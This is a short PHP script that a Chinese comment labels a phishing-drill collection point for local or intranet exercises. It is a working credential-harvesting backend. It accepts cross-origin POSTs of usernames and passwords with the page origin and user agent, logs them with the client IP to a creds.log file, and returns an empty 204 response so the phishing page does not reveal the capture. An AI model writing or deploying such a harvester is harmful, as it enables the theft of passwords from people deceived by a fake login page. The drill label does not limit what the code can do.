<?php
/**
 * 钓鱼演练采集点 — 仅本地/内网演练使用
 * 记录到同目录 creds.log（JSON Lines），并返回 204 让页面不受影响
 */
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Headers: Content-Type');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') { http_response_code(204); exit; }

$record = [
    'ts'       => date('c'),
    'username' => isset($_POST['username']) ? substr($_POST['username'], 0, 200) : '',
    'password' => isset($_POST['password']) ? substr($_POST['password'], 0, 200) : '',
    'origin'   => isset($_POST['origin'])   ? substr($_POST['origin'], 0, 500)   : '',
    'ua'       => isset($_POST['ua'])       ? substr($_POST['ua'], 0, 500)       : '',
    'ip'       => isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '',
];

$line = json_encode($record, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) . "\n";
file_put_contents(__DIR__ . '/creds.log', $line, FILE_APPEND | LOCK_EX);

http_response_code(204);
